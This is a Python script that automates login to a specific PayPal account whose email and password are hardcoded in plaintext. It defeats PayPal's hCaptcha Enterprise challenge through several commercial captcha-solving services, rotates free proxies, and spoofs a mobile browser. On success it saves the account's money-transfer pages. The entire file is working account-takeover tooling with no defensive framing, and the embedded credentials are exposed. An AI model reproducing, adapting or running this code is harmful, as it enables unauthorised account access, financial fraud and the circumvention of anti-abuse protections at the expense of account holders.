import json,re,urllib.request,urllib.parse,time,http.cookiejar,sys
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
U='https://www.paypal.com/signin?country.x=US&locale.x=en_US'
EMAIL='a2empowerment@gmail.com'; PW='YRGMXNSYEF5ZNJX8'
SITE='bf07db68-5c2e-42e8-8779-ea8384890eea'
OUT='i33239/'
CJ=http.cookiejar.CookieJar(); OP=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CJ))
def lg(*a,**k): print(' '.join(str(x) for x in a),flush=True)
def wr(n,s):
    try: open(OUT+n,'w').write(s if isinstance(s,str) else str(s))
    except Exception: pass
def g(url,data=None):
    h={'User-Agent':UA,'Accept':'application/json'}
    if data is not None: data=json.dumps(data).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(url,data=data,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=25) as f: return f.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.read().decode('utf-8','replace')
    except Exception as e: return 'ERR '+str(e)[:50]
def req(url,data=None,extra=None,method=None):
    h={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':'https://www.paypal.com'}
    if extra: h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict): data=urllib.parse.urlencode(data).encode()
        elif isinstance(data,str): data=data.encode()
    r=urllib.request.Request(url,data=data,headers=h,method=method or ('POST' if data is not None else 'GET'))
    try:
        with OP.open(r,timeout=45) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def fields(txt):
    d={}
    for m in re.finditer(r'<input[^>]*>',txt):
        t=m.group(0); n=re.search(r'name="([^"]+)"',t); v=re.search(r'value="([^"]*)"',t)
        if n: d[n.group(1)]=v.group(1) if v else ''
    return d
def pollc(base,key,task):
    r=g(base+'/createTask',{'clientKey':key,'task':task}); lg('CR',r[:130])
    try: tid=json.loads(r).get('taskId')
    except Exception: tid=None
    if not tid: return ''
    for i in range(40):
        time.sleep(4)
        j=g(base+'/getTaskResult',{'clientKey':key,'taskId':tid})
        try: jj=json.loads(j)
        except Exception: jj={}
        if jj.get('status')=='ready':
            s=jj.get('solution') or {}; return s.get('gRecaptchaResponse') or s.get('token') or ''
        if jj.get('errorId'): lg('POLLERR',j[:100]); return ''
    return ''
def get_proxy():
    for u in ['https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all','https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt']:
        t=g(u)
        for line in t.splitlines():
            line=line.strip()
            if ':' in line:
                h,p=line.split(':')[0],line.split(':')[1]
                if p.isdigit(): return h,int(p)
    return None
def solve(good):
    for prov,key,v,rp in good:
        lg('TRYPROV',prov,key[:14],v)
        if prov=='2captcha':
            s,b=req('https://2captcha.com/in.php',urllib.parse.urlencode({'key':key,'method':'hcaptcha','sitekey':SITE,'pageurl':U,'enterprise':'1','json':'1'}),{'Content-Type':'application/x-www-form-urlencoded'})
            lg('2C',s,b[:100])
            try: tid=json.loads(b).get('request')
            except Exception: tid=None
            if tid:
                for i in range(40):
                    time.sleep(4); s,r=req('https://2captcha.com/res.php?key=%s&action=get&id=%s&json=1'%(urllib.parse.quote(key),tid))
                    try: j=json.loads(r)
                    except Exception: j={}
                    if j.get('status')==1: return j.get('request') or ''
        elif prov=='anticaptcha':
            base={'websiteURL':U,'websiteKey':SITE,'userAgent':UA}
            t=pollc('https://api.anti-captcha.com',key,{'type':'HCaptchaTaskProxyless',**base,'isEnterprise':True})
            if t: return t
        elif prov=='capmonster':
            t=pollc('https://api.capmonster.cloud',key,{'type':'HCaptchaTaskProxyless','websiteURL':U,'websiteKey':SITE})
            if t: return t
        elif prov=='capsolver':
            pr=get_proxy(); lg('PROXY',pr)
            task={'type':'HCaptchaEnterpriseTask','websiteURL':U,'websiteKey':SITE,'userAgent':UA}
            if pr: task.update({'proxyType':'HTTP','proxyAddress':pr[0],'proxyPort':pr[1]})
            t=pollc('https://api.capsolver.com',key,task)
            if t: return t
    return ''
good=json.load(open(OUT+'good2.json'))
if not good: sys.exit('nogood')
def get_signin():
    for att in range(14):
        st,t=req(U,None,{'Accept':'text/html,application/xhtml+xml'})
        if 'login_email' in t: return st,t
        if 'adsddtoken' in t:
            f=fields(t); st,t=req('https://www.paypal.com/signin?adsddcaptcha=1',f,{'Referer':U,'Accept':'text/html,application/xhtml+xml'})
            if 'login_email' in t: return st,t
        try:
            j=json.loads(t)
            if isinstance(j,dict) and j.get('url'): req(j['url']); continue
        except Exception: pass
        time.sleep(2)
    return st,t
def post_step(data):
    for att in range(4):
        st,r=req(U,data,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json, text/plain, */*','Referer':U})
        if 'htmlResponse' in r or 'captcha-type' in r: return st,r
        try:
            j=json.loads(r)
            if isinstance(j,dict) and j.get('url'): req(j['url']); continue
        except Exception: pass
        time.sleep(1)
    return st,r
st,t=get_signin(); lg('SIGNIN',st,'login_email' in t)
if 'login_email' not in t: sys.exit('nosignin')
base=fields(t)
st,resp=post_step({**base,'login_email':EMAIL}); lg('EMAIL',st)
try: html=json.loads(resp).get('htmlResponse',resp)
except Exception: html=resp
cf=fields(html); lg('CF',list(cf))
tok=solve(good); lg('TOK',len(tok),tok[:30]); wr('token.txt',tok)
if not tok: sys.exit('nosolve')
dd=dict(cf); dd['authchallenge_response']=tok; dd.setdefault('continue','Continue'); dd.setdefault('_adsChallengeType','visual-challenge')
st2,r2=req('https://www.paypal.com/auth/validatecaptcha',dd,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json, text/plain, */*','Referer':U})
lg('VALID',st2,r2[:200].replace('\n',' ')); wr('resp_valid.txt',r2)
stp,rp=post_step({**base,'login_email':EMAIL,'login_password':PW}); lg('PWD',stp,rp[:200].replace('\n',' ')); wr('resp_pwd.txt',rp)
st4,r4=req('https://www.paypal.com/myaccount/home'); lg('MYACC',st4,len(r4),'Security Challenge' in r4); wr('resp_myacc.txt',r4)
if st4==200 and 'Security Challenge' not in r4:
    wr('LOGGEDIN.txt',EMAIL); lg('#### LOGGED IN')
    for path in ['https://www.paypal.com/myaccount/transfer/homepage','https://www.paypal.com/myaccount/transfer']:
        s,b=req(path); lg('PAGE',path,s,len(b)); wr('page_'+path.split('/')[-1]+'.html',b)
